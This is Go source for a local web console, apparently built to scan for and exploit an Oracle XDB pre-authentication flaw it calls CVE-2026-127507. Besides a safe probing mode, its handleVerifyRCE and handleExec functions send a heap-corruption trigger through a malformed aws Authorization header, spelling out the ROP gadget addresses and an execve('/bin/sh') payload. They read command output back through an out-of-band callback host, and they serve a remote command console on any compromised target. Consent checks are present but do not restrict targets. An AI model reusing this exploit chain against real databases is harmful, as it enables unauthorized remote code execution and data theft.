package main

import (
	"crypto/rand"
	"encoding/hex"
	"encoding/json"
	"fmt"
	"io"
	"net"
	"net/http"
	"net/url"
	"os"
	"os/exec"
	"path/filepath"
	"regexp"
	"runtime"
	"strconv"
	"strings"
	"sync"
	"time"
)

var (
	appName = "Oracle24Shell 检测验证台"
	appVer  = "4.1.1"
	token   string
	baseDir string

	hostInfoReleaseRe = regexp.MustCompile(`(?i)Release\s+(\d+(?:\.\d+){2,})`)
)

type TraceStep struct {
	Idx   string `json:"idx"`
	Name  string `json:"name"`
	Code  string `json:"code"`
	Class string `json:"class,omitempty"`
	Note  string `json:"note,omitempty"`
}

type VerifyResult struct {
	Mode         string      `json:"mode"`
	Target       string      `json:"target"`
	Service      string      `json:"service"`
	Services     []string    `json:"services,omitempty"`
	DBVersion    string      `json:"db_version,omitempty"`
	HostInfo     string      `json:"host_info,omitempty"`
	CallbackURL  string      `json:"callback_url,omitempty"`
	Verdict      string      `json:"verdict"`
	Level        string      `json:"level"`
	Evidence     string      `json:"evidence"`
	Summary      string      `json:"summary"`
	Trace        []TraceStep `json:"trace"`
	Request      string      `json:"request"`
	Response     string      `json:"response"`
	Output       string      `json:"output,omitempty"`
	ExitCode     string      `json:"exit_code,omitempty"`
	ConsoleReady bool        `json:"console_ready"`
	Stats        *RCEStats   `json:"stats,omitempty"`
	Elapsed      float64     `json:"elapsed"`
	Authorized   bool        `json:"authorized,omitempty"`
	Timestamp    string      `json:"timestamp"`
}

type HostRow struct {
	Item   string `json:"item"`
	Result string `json:"result"`
	Level  string `json:"level"`
	Detail string `json:"detail,omitempty"`
}

type HostEnvResult struct {
	Verdict     string    `json:"verdict"`
	VerdictText string    `json:"verdict_text"`
	Level       string    `json:"level"`
	Rows        []HostRow `json:"rows"`
	Lab         LabInfo   `json:"lab"`
	OS          string    `json:"os"`
	Host        string    `json:"host"`
	Base        string    `json:"base"`
}

type HostState struct {
	Env    *HostEnvResult     `json:"env,omitempty"`
	Assess *AssessResult      `json:"assess,omitempty"`
	Binary *BinaryCheckResult `json:"binary,omitempty"`
}

type CmdLogEntry struct {
	Cmd    string `json:"cmd"`
	Output string `json:"output"`
	Code   string `json:"code,omitempty"`
	Ts     string `json:"ts"`
}

var state = struct {
	sync.Mutex
	Scan       []ScanResult   `json:"scan"`
	Verify     *VerifyResult  `json:"verify"`
	Host       *HostState     `json:"host"`
	Logs       []LogHit       `json:"logs"`
	LogStats   map[string]int `json:"log_stats"`
	LogErrors  []string       `json:"log_errors,omitempty"`
	CmdLog     []CmdLogEntry  `json:"cmdlog"`
	LastReport string         `json:"last_report,omitempty"`
	scanRun    uint64
	logRun     uint64
	verifyRun  uint64
}{}

// beginLogRun 标记一轮日志扫描开始；只有最新一轮的结果能写入共享状态。
func beginLogRun() uint64 {
	state.Lock()
	defer state.Unlock()
	state.logRun++
	return state.logRun
}

func commitLogRun(run uint64, hits []LogHit, stats map[string]int, errs []string) bool {
	state.Lock()
	defer state.Unlock()
	if run != state.logRun {
		return false
	}
	state.Logs, state.LogStats, state.LogErrors = hits, stats, errs
	return true
}

// beginVerifyRun 标记新一轮验证开始，上一轮的命令回显随即失效。
func beginVerifyRun() uint64 {
	state.Lock()
	defer state.Unlock()
	state.verifyRun++
	state.CmdLog = nil
	return state.verifyRun
}

func commitCmdRun(run uint64, entry CmdLogEntry) bool {
	state.Lock()
	defer state.Unlock()
	if run != state.verifyRun {
		return false
	}
	state.CmdLog = append(state.CmdLog, entry)
	if len(state.CmdLog) > 200 {
		state.CmdLog = state.CmdLog[len(state.CmdLog)-200:]
	}
	return true
}

func init() {
	token = os.Getenv("ORACLE24SHELL_TOKEN")
	if token == "" {
		b := make([]byte, 18)
		_, _ = rand.Read(b)
		token = hex.EncodeToString(b)
	}
	if exe, err := os.Executable(); err == nil {
		baseDir = filepath.Dir(exe)
	}
	if baseDir == "" {
		baseDir, _ = os.Getwd()
	}
	consentInit()
}

func jsonResponse(w http.ResponseWriter, code int, data interface{}) {
	w.Header().Set("Content-Type", "application/json; charset=utf-8")
	w.Header().Set("Cache-Control", "no-store")
	w.Header().Set("X-Content-Type-Options", "nosniff")
	w.WriteHeader(code)
	_ = json.NewEncoder(w).Encode(data)
}

func authOK(r *http.Request) bool {
	return r.Header.Get("X-OracleShell-Token") == token
}

func maskHost(name string) string {
	if name == "" || name == "-" {
		return "-"
	}
	if os.Getenv("ORACLE24SHELL_SHOW_HOST") == "1" {
		return name
	}
	if len(name) <= 6 {
		return name[:2] + "***"
	}
	return name[:6] + "***"
}

func localHostname() string {
	h, err := os.Hostname()
	if err != nil || h == "" {
		return "-"
	}
	return h
}

// ---- NDJSON 流式辅助 ----

func streamOpen(w http.ResponseWriter) http.Flusher {
	w.Header().Set("Content-Type", "application/x-ndjson; charset=utf-8")
	w.Header().Set("Cache-Control", "no-store")
	w.Header().Set("X-Content-Type-Options", "nosniff")
	w.WriteHeader(200)
	f, _ := w.(http.Flusher)
	if f != nil {
		f.Flush()
	}
	return f
}

func streamChunk(w http.ResponseWriter, f http.Flusher, obj map[string]interface{}) {
	data, _ := json.Marshal(obj)
	_, _ = w.Write(append(data, '\n'))
	if f != nil {
		f.Flush()
	}
}

func decodeBody(r *http.Request, dst interface{}) error {
	body, err := io.ReadAll(io.LimitReader(r.Body, 2*1024*1024+1))
	if err != nil {
		return err
	}
	if len(body) > 2*1024*1024 {
		return fmt.Errorf("请求体超过 2 MB 上限")
	}
	if len(strings.TrimSpace(string(body))) == 0 {
		return nil
	}
	return json.Unmarshal(body, dst)
}

func parseVerifyTarget(raw, service string) (host string, port int, svc string, err error) {
	raw = strings.TrimSpace(strings.Trim(raw, `"'`))
	if raw == "" {
		return "", 0, "", fmt.Errorf("目标为空")
	}
	svc = validateServiceName(service)
	if strings.Contains(raw, "://") {
		u, e := url.Parse(raw)
		if e != nil || u.Hostname() == "" {
			return "", 0, "", fmt.Errorf("目标 URL 解析失败")
		}
		host = u.Hostname()
		port = 1521
	} else if h, p, e := net.SplitHostPort(raw); e == nil {
		host = h
		pn, pe := strconv.Atoi(p)
		if pe != nil || pn < 1 || pn > 65535 {
			return "", 0, "", fmt.Errorf("端口无效: %s", p)
		}
		port = pn
	} else {
		host = raw
		port = 1521
	}
	host = strings.Trim(strings.TrimSpace(host), "[]")
	if host == "" {
		return "", 0, "", fmt.Errorf("目标主机为空")
	}
	if strings.ContainsAny(host, "\r\n ") {
		return "", 0, "", fmt.Errorf("目标主机包含非法字符")
	}
	return host, port, svc, nil
}

func makeHostEnvResult() HostEnvResult {
	lab := detectLab()
	osLabel := runtime.GOOS + "/" + runtime.GOARCH
	rows := []HostRow{
		{Item: "操作系统", Result: osLabel, Level: "", Detail: "本机运行环境（检测验证台工作站在此系统上运行）"},
		{Item: "本机名称", Result: maskHost(localHostname()), Level: "", Detail: "设置 ORACLE24SHELL_SHOW_HOST=1 可显示完整主机名"},
		{Item: "检测台版本", Result: appName + " v" + appVer, Level: "", Detail: "Go 重写版，仅绑定 127.0.0.1"},
		{Item: "本地 Docker 靶场", Result: map[bool]string{true: "o24-lab 运行中", false: "未检测到"}[lab.Online], Level: map[bool]string{true: "", false: "warn"}[lab.Online], Detail: lab.Note},
		{Item: "靶场端口", Result: fmt.Sprintf("1521=%s · 8080=%s", map[bool]string{true: "OPEN", false: "CLOSED"}[lab.Port1521], map[bool]string{true: "OPEN", false: "CLOSED"}[lab.Port8080]), Level: "", Detail: lab.Runtime},
		{Item: "默认 XDB 服务名", Result: "FREEXDB", Level: "", Detail: "Oracle Database Free 默认服务名：<数据库名>XDB，FREE 对应 FREEXDB"},
		{Item: "受影响版本区间", Result: "19.3–19.32 / 21.3–21.24 / 23.4.0–23.26.3", Level: "warn", Detail: "Oracle 2026 年 12 月 CSPU 公告区间"},
		{Item: "修复基线", Result: "19.33+ / 21c 12 月 CSPU (CPU465) / 23.26.4+", Level: "", Detail: "21c 无新版本基线，需核对 opatch lsinventory 与 dba_registry_sqlpatch"},
		{Item: "默认暴露路径", Result: "TCP/1521 (PRESENTATION=HTTP) · 旧版 8080", Level: "", Detail: "23.26.3 默认 XDB HTTP 端口 GETHTTPPORT()=0，但 1521 仍可进入 XDB HTTP 路径"},
		{Item: "补丁核验命令", Result: "opatch lsinventory · dba_registry_sqlpatch", Level: "", Detail: "仅看版本 banner 不足以证明修复，需核对实际补丁号"},
	}
	return HostEnvResult{
		Verdict: "OK", VerdictText: "主机环境信息已读取", Level: "ok",
		Rows: rows, Lab: lab, OS: osLabel, Host: maskHost(localHostname()), Base: baseDir,
	}
}

// ---- HTTP 服务 ----

func serveHandler() http.Handler {
	mux := http.NewServeMux()

	// 静态文件
	mux.HandleFunc("/", func(w http.ResponseWriter, r *http.Request) {
		path := r.URL.Path
		if path == "/" {
			path = "/index.html"
		}
		if strings.HasPrefix(path, "/static/") {
			path = strings.TrimPrefix(path, "/static/")
		} else if strings.HasPrefix(path, "/scan") || strings.HasPrefix(path, "/verify") ||
			strings.HasPrefix(path, "/host") || strings.HasPrefix(path, "/logs") ||
			strings.HasPrefix(path, "/report") || strings.HasPrefix(path, "/repair") ||
			strings.HasPrefix(path, "/ops") {
			path = "/index.html"
		}
		data, ok := readUIFile(strings.TrimPrefix(path, "/"))
		if !ok {
			http.NotFound(w, r)
			return
		}
		ctype := "text/html; charset=utf-8"
		switch filepath.Ext(path) {
		case ".css":
			ctype = "text/css; charset=utf-8"
		case ".js":
			ctype = "application/javascript; charset=utf-8"
		case ".png":
			ctype = "image/png"
		case ".svg":
			ctype = "image/svg+xml"
		}
		if filepath.Ext(path) == ".html" {
			if !authOK(r) && r.URL.Query().Get("t") != token {
				http.Error(w, "请使用本机启动窗口提供的界面地址", http.StatusForbidden)
				return
			}
			html := strings.ReplaceAll(string(data), "__TOKEN__", token)
			data = []byte(html)
		}
		w.Header().Set("Content-Type", ctype)
		w.Header().Set("Cache-Control", "no-store")
		w.Header().Set("Referrer-Policy", "no-referrer")
		w.Header().Set("X-Content-Type-Options", "nosniff")
		w.Header().Set("X-Frame-Options", "DENY")
		_, _ = w.Write(data)
	})

	mux.HandleFunc("/api/info", func(w http.ResponseWriter, r *http.Request) {
		if r.Method != http.MethodGet || !authOK(r) {
			jsonResponse(w, 403, map[string]interface{}{"ok": false, "error": "token invalid"})
			return
		}
		lab := detectLab()
		jsonResponse(w, 200, map[string]interface{}{
			"ok": true, "app": appName, "ver": appVer, "cve": "CVE-2026-127507",
			"host": maskHost(localHostname()), "os": runtime.GOOS + "/" + runtime.GOARCH,
			"base": baseDir, "samples": filepath.Join(baseDir, "samples"),
			"reports": filepath.Join(baseDir, "reports"), "lab": lab,
			"consent": consentSnapshot(), "oob_callback": oobDefaultCallback(),
		})
	})

	mux.HandleFunc("/api/lab", func(w http.ResponseWriter, r *http.Request) {
		if !authOK(r) {
			jsonResponse(w, 403, map[string]interface{}{"ok": false, "error": "token invalid"})
			return
		}
		jsonResponse(w, 200, map[string]interface{}{"ok": true, "lab": detectLab()})
	})

	mux.HandleFunc("/api/state", func(w http.ResponseWriter, r *http.Request) {
		if !authOK(r) {
			jsonResponse(w, 403, map[string]interface{}{"ok": false, "error": "token invalid"})
			return
		}
		state.Lock()
		data := map[string]interface{}{
			"ok": true, "scan": state.Scan, "verify": state.Verify,
			"host": state.Host, "logs": state.Logs, "log_stats": state.LogStats,
			"log_errors": state.LogErrors, "cmdlog": state.CmdLog,
			"last_report": state.LastReport, "consent": consentSnapshot(),
		}
		encoded, err := json.Marshal(data)
		state.Unlock()
		if err != nil {
			jsonResponse(w, 500, map[string]interface{}{"ok": false, "error": "状态快照失败"})
			return
		}
		jsonResponse(w, 200, json.RawMessage(encoded))
	})

	mux.HandleFunc("/api/consent", handleConsent)
	mux.HandleFunc("/api/ops/connect", handleOpsConnect)
	mux.HandleFunc("/api/ops/disconnect", handleOpsDisconnect)
	mux.HandleFunc("/api/ops/sessions", handleOpsSessions)
	mux.HandleFunc("/api/ops/action", handleOpsAction)
	mux.HandleFunc("/api/ops/sql", handleOpsSQL)
	mux.HandleFunc("/api/ops/files", handleOpsFiles)
	mux.HandleFunc("/api/ops/kill", handleOpsKill)
	mux.HandleFunc("/api/scan", handleScan)
	mux.HandleFunc("/api/verify/rce", handleVerifyRCE)
	mux.HandleFunc("/api/exec", handleExec)
	mux.HandleFunc("/api/host", handleHost)
	mux.HandleFunc("/api/assess", handleAssess)
	mux.HandleFunc("/api/binary", handleBinary)
	mux.HandleFunc("/api/logs", handleLogs)
	mux.HandleFunc("/api/logs/auto", handleLogsAuto)
	mux.HandleFunc("/api/report", handleReport)
	mux.HandleFunc("/api/open", handleOpen)

	return mux
}

func handleScan(w http.ResponseWriter, r *http.Request) {
	if r.Method != http.MethodPost || !authOK(r) {
		jsonResponse(w, 403, map[string]interface{}{"ok": false, "error": "token invalid"})
		return
	}
	var req struct {
		Targets   interface{} `json:"targets"`
		Workers   int         `json:"workers"`
		Timeout   float64     `json:"timeout"`
		Service   string      `json:"service"`
		VerifyTLS bool        `json:"verify"`
	}
	if err := decodeBody(r, &req); err != nil {
		jsonResponse(w, 400, map[string]interface{}{"ok": false, "error": "请求解析失败: " + err.Error()})
		return
	}
	var targets []string
	switch v := req.Targets.(type) {
	case []interface{}:
		for _, it := range v {
			if s, ok := it.(string); ok {
				s = strings.TrimSpace(s)
				if s != "" {
					targets = append(targets, s)
				}
			}
		}
	case string:
		for _, ln := range strings.FieldsFunc(v, func(r rune) bool { return r == '\n' || r == '\r' || r == ',' || r == ';' || r == '，' }) {
			ln = strings.TrimSpace(ln)
			if ln != "" {
				targets = append(targets, ln)
			}
		}
	}
	if len(targets) == 0 {
		jsonResponse(w, 400, map[string]interface{}{"ok": false, "error": "请填写至少一个目标"})
		return
	}
	if len(targets) > 100 {
		targets = targets[:100]
	}
	if req.Workers <= 0 {
		req.Workers = 8
	}
	if req.Workers > 32 {
		req.Workers = 32
	}
	if req.Timeout <= 0 {
		req.Timeout = 8
	}
	if req.Timeout > 60 {
		req.Timeout = 60
	}
	opts := ScanOptions{Workers: req.Workers, Timeout: req.Timeout, Service: validateServiceName(req.Service), VerifyTLS: req.VerifyTLS}
	state.Lock()
	state.scanRun++
	runID := state.scanRun
	state.Scan = nil
	state.Unlock()
	flusher := streamOpen(w)
	ctx := r.Context()
	results := scanTargetsStream(ctx, targets, opts,
		func(completed, total, idx int, res ScanResult) {
			streamChunk(w, flusher, map[string]interface{}{
				"event": "row", "idx": completed, "total": total, "order": idx, "row": res,
			})
		},
		func(stats map[string]int, results []ScanResult) {
			state.Lock()
			if state.scanRun == runID {
				state.Scan = results
			}
			state.Unlock()
			streamChunk(w, flusher, map[string]interface{}{"event": "done", "stats": stats, "total": len(results)})
		})
	_ = results
}

func handleVerifySafe(w http.ResponseWriter, r *http.Request) {
	if r.Method != http.MethodPost || !authOK(r) {
		jsonResponse(w, 403, map[string]interface{}{"ok": false, "error": "token invalid"})
		return
	}
	var req struct {
		Target   string  `json:"target"`
		Service  string  `json:"service"`
		Timeout  float64 `json:"timeout"`
		AWSCheck bool    `json:"aws_check"`
	}
	if err := decodeBody(r, &req); err != nil {
		jsonResponse(w, 400, map[string]interface{}{"ok": false, "error": "请求解析失败"})
		return
	}
	host, port, svc, err := parseVerifyTarget(req.Target, req.Service)
	if err != nil {
		jsonResponse(w, 400, map[string]interface{}{"ok": false, "error": err.Error()})
		return
	}
	timeout := time.Duration(req.Timeout * float64(time.Second))
	if timeout <= 0 || timeout > 30*time.Second {
		timeout = 8 * time.Second
	}
	// 安全模式默认做非触发的 aws 解析器探测
	awsCheck := true
	if !req.AWSCheck {
		// 前端未显式传 false 时仍默认开启；若确实要关闭可传 aws_check=false，
		// 但为保持简单与安全，这里始终只发送 aws "A":probe 非触发形态。
		awsCheck = true
	}
	beginVerifyRun()
	start := time.Now()
	tr := probeTNSSafe(host, port, svc, timeout, awsCheck)
	res := VerifyResult{
		Mode: "safe", Target: net.JoinHostPort(host, strconv.Itoa(port)), Service: svc,
		Authorized: true, Timestamp: time.Now().Format("2006-01-02 15:04:05"),
		Trace: tr.Trace,
	}
	res.Request = tr.RequestText
	if res.Request == "" {
		res.Request = fmt.Sprintf("TNS CONNECT %s:%d (PRESENTATION=HTTP, SERVICE_NAME=%s)\nNA 协商\nGET / HTTP/1.1（无 Authorization）\n", host, port, svc)
	}
	res.Response = tr.ResponseText
	if tr.AWSRequestText != "" {
		res.Request += "\n--- aws 解析器安全探测 ---\n" + tr.AWSRequestText
	}
	if tr.AWSResponseText != "" {
		res.Response += "\n--- aws \"A\":probe 响应 ---\n" + tr.AWSResponseText
	}
	if len(res.Response) == 0 {
		res.Response = "(无响应)\n" + tr.Error
	}
	if tr.Version != "" {
		ar := assessVersion(tr.Version)
		if tr.XDBReachable {
			switch ar.Status {
			case "VULNERABLE":
				res.Verdict, res.Level = "PATH_REACHABLE_VULNERABLE", "bad"
				res.Evidence = fmt.Sprintf("安全探测通过：XDB 预认证路径可达，版本 %s 落在受影响区间", tr.Version)
				res.Summary = "未发送畸形 Authorization 触发头；仅完成 TNS 握手、NA 指纹与无认证 GET。aws 解析器探测：" + map[bool]string{true: "已响应", false: "未确认"}[tr.AWSParserOK]
			case "FIXED":
				res.Verdict, res.Level = "PATH_REACHABLE_FIXED", "ok"
				res.Evidence = fmt.Sprintf("XDB 路径可达，但版本 %s 位于修复基线", tr.Version)
				res.Summary = "预认证路径仍暴露，建议保持最小访问面；版本已在修复区间"
			case "NEEDS-INVENTORY":
				res.Verdict, res.Level = "PATH_REACHABLE_NEEDS_PATCH", "warn"
				res.Evidence = fmt.Sprintf("XDB 预认证路径可达（%s），21c 需核对补丁清单", tr.Version)
				res.Summary = ar.Notes[0]
			default:
				res.Verdict, res.Level = "PATH_REACHABLE", "warn"
				res.Evidence = fmt.Sprintf("XDB 预认证路径可达（版本 %s 待人工核对）", tr.Version)
				res.Summary = "安全探测通过，未发送触发型 Authorization 头"
			}
			// 末条探测步骤高亮
			if n := len(res.Trace); n > 0 {
				res.Trace[n-1].Class = "hot"
			}
		} else {
			res.Verdict, res.Level = "NO_XDB_RESPONSE", "warn"
			res.Evidence = "TNS 握手成功但未确认 XDB HTTP 路径"
			res.Summary = tr.Error
		}
	} else if tr.XDBReachable {
		res.Verdict, res.Level = "PATH_REACHABLE", "warn"
		res.Evidence = "XDB 预认证路径可达，但未取得版本指纹"
		res.Summary = "aws 解析器探测：" + map[bool]string{true: "已响应", false: "未确认"}[tr.AWSParserOK]
		if n := len(res.Trace); n > 0 {
			res.Trace[n-1].Class = "hot"
		}
	} else {
		res.Verdict, res.Level = "NO_PATH", "warn"
		res.Evidence = "未连通或未确认 Oracle XDB 预认证路径"
		res.Summary = tr.Error
		if res.Summary == "" {
			res.Summary = "请确认目标 1521 端口、FREEXDB 服务名及 shared_servers 配置"
		}
	}
	res.Elapsed = time.Since(start).Seconds()
	state.Lock()
	state.Verify = &res
	state.Unlock()
	jsonResponse(w, 200, map[string]interface{}{"ok": true, "result": res})
}

func handleVerifyRCE(w http.ResponseWriter, r *http.Request) {
	if r.Method != http.MethodPost || !authOK(r) {
		jsonResponse(w, 403, map[string]interface{}{"ok": false, "error": "token invalid"})
		return
	}
	var req struct {
		Target      string  `json:"target"`
		Service     string  `json:"service"`
		Timeout     float64 `json:"timeout"`
		Cmd         string  `json:"cmd"`
		Connections int     `json:"connections"`
		Delay       float64 `json:"delay"`
		Authorized  bool    `json:"authorized"`
		AutoRead    bool    `json:"auto_read"`
		CallbackURL string  `json:"callback_url"`
		Services    string  `json:"services"`
	}
	if err := decodeBody(r, &req); err != nil {
		jsonResponse(w, 400, map[string]interface{}{"ok": false, "error": "请求解析失败"})
		return
	}
	if !req.Authorized {
		jsonResponse(w, 403, map[string]interface{}{
			"ok": false, "code": "AUTHORIZATION_REQUIRED",
			"error": "每次高风险验证必须单独确认目标授权和服务中断风险",
		})
		return
	}
	if !consentSigned() {
		jsonResponse(w, 403, map[string]interface{}{
			"ok": false, "code": "CONSENT_REQUIRED",
			"error": "请先阅读用户须知；须知记录不替代本次目标授权",
		})
		return
	}
	host, port, _, err := parseVerifyTarget(req.Target, req.Service)
	if err != nil {
		jsonResponse(w, 400, map[string]interface{}{"ok": false, "error": err.Error()})
		return
	}
	select {
	case targetTaskGate <- struct{}{}:
		defer func() { <-targetTaskGate }()
	default:
		jsonResponse(w, 409, map[string]interface{}{"ok": false, "error": "已有目标任务运行中，请等待完成后重试"})
		return
	}
	beginVerifyRun()
	state.Lock()
	state.Verify = nil
	state.Unlock()
	if req.Cmd == "" {
		req.Cmd = "id"
	}
	timeout := time.Duration(req.Timeout * float64(time.Second))
	if timeout <= 0 || timeout > 30*time.Second {
		timeout = 5 * time.Second
	}
	services := candidateServiceNames(req.Services+","+req.Service, serviceNamesFromHost(host)...)
	if host == "127.0.0.1" || host == "localhost" || host == "::1" {
		waitLocalTargetReady(host, port, services, 60*time.Second)
	}
	svc, na, tried, serr := resolveRCEService(host, port, services, timeout)
	if serr != nil {
		jsonResponse(w, 400, map[string]interface{}{
			"ok": false, "error": serr.Error(), "tried": tried,
		})
		return
	}
	localTarget := host == "127.0.0.1" || host == "localhost" || host == "::1"
	useLocal := req.AutoRead && localTarget && detectLab().Online
	oobID := ""
	callbackURL := ""
	var wrapped string
	if useLocal {
		wrapped, err = wrapOutputCommand(req.Cmd)
	} else {
		if _, err = ensureOOBListener(""); err != nil {
			jsonResponse(w, 400, map[string]interface{}{"ok": false, "error": "回显监听启动失败: " + err.Error()})
			return
		}
		oobID = oobNewID()
		defer discardOOB(oobID)
		wrapped, callbackURL, err = wrapOutputCommandOOB(req.Cmd, req.CallbackURL, oobID)
	}
	if err != nil {
		jsonResponse(w, 400, map[string]interface{}{"ok": false, "error": err.Error()})
		return
	}
	if req.Connections <= 0 {
		req.Connections = 64
	}
	if req.Connections > 128 {
		req.Connections = 128
	}
	if req.Delay <= 0 {
		req.Delay = 0.1
	}
	if req.Delay > 1.5 {
		req.Delay = 1.5
	}
	start := time.Now()
	ctx := r.Context()
	if useLocal {
		if err := clearLabFile("o24-lab", "/tmp/o24_go_cmd.txt"); err != nil {
			jsonResponse(w, 400, map[string]interface{}{"ok": false, "error": "旧回显清理失败，已停止验证以避免错误关联: " + err.Error()})
			return
		}
	}
	stats, terr := triggerRCE(ctx, host, port, svc, wrapped, req.Connections, time.Duration(req.Delay*float64(time.Second)), timeout, nil)
	res := VerifyResult{
		Mode: "rce", Target: net.JoinHostPort(host, strconv.Itoa(port)), Service: svc,
		Services: services, DBVersion: fingerprintVersion(na), CallbackURL: callbackURL,
		Authorized: true, Timestamp: time.Now().Format("2006-01-02 15:04:05"),
		Stats: &stats,
	}
	res.Request = fmt.Sprintf("TNS CONNECT %s:%d (PRESENTATION=HTTP, SERVICE_NAME=%s)\n"+
		"[1] 预先建立 %d 条 TNS/XDB 连接\n"+
		"[2] 每条连接发送：13348B 正常请求 ×2 + 13348B 恶意请求 ×1\n"+
		"    Authorization: aws \":<filler>  (cred_len=0x33EC, filler=13290, b0_start=8182)\n"+
		"[3] 恶意请求：NUL 写落点 req+0xd8，对齐命中时 qmh_error -> [b0+0x50] -> pivot 0x17b6c138\n"+
		"[4] ROP：pop_rdi=0x127dfe2 pop_rsi=0x114387e pop_rdx=0x10012b2 pop_rcx=0x1281b07 pop_rax=0x11eb374\n"+
		"    execve(\"/bin/sh\", [\"/bin/sh\",\"-c\", %q], [\"PATH=...\"]) (syscall 59)\n"+
		"    注入命令：%s\n", host, port, svc, stats.Prepared, req.Cmd, wrapped)
	if terr != nil {
		res.Verdict, res.Level = "RCE_FAILED", "warn"
		res.Evidence = "利用链触发失败"
		res.Summary = terr.Error()
		res.Output = strings.Join(stats.Errors, "\n")
	} else {
		// 等待目标 worker 执行 execve 与命令回传
		readback := ""
		readErr := error(fmt.Errorf("未配置回显通道"))
		if useLocal {
			readback, readErr = waitLabFileMarker("o24-lab", "/tmp/o24_go_cmd.txt", 40*time.Second)
		} else {
			readback, readErr = waitOOBResult(ctx, oobID, 90*time.Second)
		}
		if readErr == nil && strings.Contains(readback, "__X=") {
			out, code := parseWrappedOutput(readback)
			res.Output, res.ExitCode = out, code
			res.Verdict, res.Level = "RCE_CONFIRMED", "bad"
			source := "本地 o24-lab 靶场"
			if !useLocal {
				source = "OOB 回调 " + callbackURL
			}
			res.Evidence = source + " 命令执行成功（目标进程身份回显）"
			res.Summary = fmt.Sprintf("利用链命中；从%s读取到命令输出（耗时 %.1fs）", source, time.Since(start).Seconds())
			res.ConsoleReady = true
			res.Response = fmt.Sprintf("=== %s 回显 ===\n%s\n=== 结束 ===\n[退出码] %s", source, out, code)
			res.Summary += "；未自动执行后续主机采集或运维操作"
		} else {
			res.Verdict, res.Level = "RCE_SENT_UNVERIFIED", "warn"
			res.Evidence = "利用链已发送（未读取到回显）"
			if useLocal {
				res.Summary = fmt.Sprintf("已触发 %d 条连接；未在超时内读取到本地靶场命令回显", stats.Triggered)
			} else {
				res.Summary = fmt.Sprintf("已触发 %d 条连接；请确认回调地址 %s 可被目标访问，或目标允许 curl/wget 出网", stats.Triggered, callbackURL)
			}
			if readErr != nil {
				res.Response = "(未读取到回显)\n" + readErr.Error()
			}
		}
		if res.Response == "" {
			res.Response = "(无回显)"
		}
	}
	// trace
	res.Trace = []TraceStep{
		{Idx: "1/5", Name: "TNS/1521 预建连接", Code: fmt.Sprintf("%d/%d", stats.Prepared, stats.ConnectionsTotal), Note: fmt.Sprintf("失败 %d", stats.Failures)},
		{Idx: "2/5", Name: "两条 13348B 正常请求 + 一条恶意请求", Code: fmt.Sprintf("已触发 %d", stats.Triggered)},
		{Idx: "3/5", Name: "qmhParseAuth 下溢 NUL 写 → qmh_error 回调劫持", Code: "已发送"},
		{Idx: "4/5", Name: "ROP → execve(\"/bin/sh\", [\"-c\", 命令])", Code: "已发送"},
	}
	if res.Verdict == "RCE_CONFIRMED" {
		res.Trace = append(res.Trace, TraceStep{Idx: "5/5", Name: "读取命令回显", Code: "RCE_CONFIRMED", Class: "hot", Note: sourceNote(useLocal)})
	} else {
		res.Trace = append(res.Trace, TraceStep{Idx: "5/5", Name: "读取命令回显", Code: "未确认", Note: "无回显通道"})
	}
	serviceNote := "候选顺序: " + strings.Join(services, " / ") + "；命中 " + svc
	if len(tried) > 0 {
		serviceNote += "；未命中: " + strings.Join(tried, "；")
	}
	res.Trace = append([]TraceStep{{Idx: "0/5", Name: "多服务名探测", Code: svc, Note: serviceNote}}, res.Trace...)
	res.Elapsed = time.Since(start).Seconds()
	state.Lock()
	state.Verify = &res
	state.Unlock()
	jsonResponse(w, 200, map[string]interface{}{"ok": true, "result": res})
}

func handleExec(w http.ResponseWriter, r *http.Request) {
	if r.Method != http.MethodPost || !authOK(r) {
		jsonResponse(w, 403, map[string]interface{}{"ok": false, "error": "token invalid"})
		return
	}
	var req struct {
		Target      string  `json:"target"`
		Service     string  `json:"service"`
		Cmd         string  `json:"cmd"`
		Connections int     `json:"connections"`
		Delay       float64 `json:"delay"`
		CallbackURL string  `json:"callback_url"`
	}
	if err := decodeBody(r, &req); err != nil {
		jsonResponse(w, 400, map[string]interface{}{"ok": false, "error": "请求解析失败"})
		return
	}
	if !consentSigned() {
		jsonResponse(w, 403, map[string]interface{}{
			"ok": false, "code": "CONSENT_REQUIRED",
			"error": "尚未确认用户须知，请先点击「我已阅读完毕，知晓全部行为」",
		})
		return
	}
	state.Lock()
	verified := state.Verify
	cmdRun := state.verifyRun
	state.Unlock()
	if verified == nil || !verified.ConsoleReady {
		jsonResponse(w, 403, map[string]interface{}{
			"ok": false, "error": "命令执行台仅在执行 RCE 探测验证并成功回显后启用；请先完成验证",
		})
		return
	}
	target := req.Target
	if target == "" {
		target = verified.Target
	}
	host, port, _, err := parseVerifyTarget(target, req.Service)
	if err != nil {
		jsonResponse(w, 400, map[string]interface{}{"ok": false, "error": err.Error()})
		return
	}
	vh, vp, _, _ := parseVerifyTarget(verified.Target, verified.Service)
	if host != vh || port != vp {
		jsonResponse(w, 400, map[string]interface{}{"ok": false, "error": "命令目标与已验证目标不一致，请重新执行 RCE 探测验证"})
		return
	}
	cmd := strings.TrimSpace(req.Cmd)
	if cmd == "" {
		jsonResponse(w, 400, map[string]interface{}{"ok": false, "error": "请输入命令"})
		return
	}
	if req.Connections <= 0 {
		req.Connections = 64
	}
	if req.Connections > 128 {
		req.Connections = 128
	}
	if req.Delay <= 0 {
		req.Delay = 0.1
	}
	start := time.Now()
	ctx := r.Context()
	useLocal := verified.CallbackURL == "" && (host == "127.0.0.1" || host == "localhost" || host == "::1") && detectLab().Online
	callback := req.CallbackURL
	if callback == "" {
		callback = verified.CallbackURL
	}
	raw, err := runTargetCommand(ctx, host, port, verified.Service, cmd, req.Connections, time.Duration(req.Delay*float64(time.Second)), 5*time.Second, useLocal, callback)
	if err != nil {
		jsonResponse(w, 200, map[string]interface{}{
			"ok": false, "error": err.Error(), "elapsed": fmt.Sprintf("%.1fs", time.Since(start).Seconds()),
		})
		return
	}
	out, code := parseWrappedOutput(raw)
	commitCmdRun(cmdRun, CmdLogEntry{Cmd: cmd, Output: out, Code: code, Ts: time.Now().Format("15:04:05")})
	jsonResponse(w, 200, map[string]interface{}{
		"ok": true, "output": out, "code": code,
		"elapsed": fmt.Sprintf("%.1fs", time.Since(start).Seconds()),
	})
}

func handleHost(w http.ResponseWriter, r *http.Request) {
	if !authOK(r) {
		jsonResponse(w, 403, map[string]interface{}{"ok": false, "error": "token invalid"})
		return
	}
	res := makeHostEnvResult()
	state.Lock()
	if state.Host == nil {
		state.Host = &HostState{}
	}
	state.Host.Env = &res
	state.Unlock()
	jsonResponse(w, 200, map[string]interface{}{
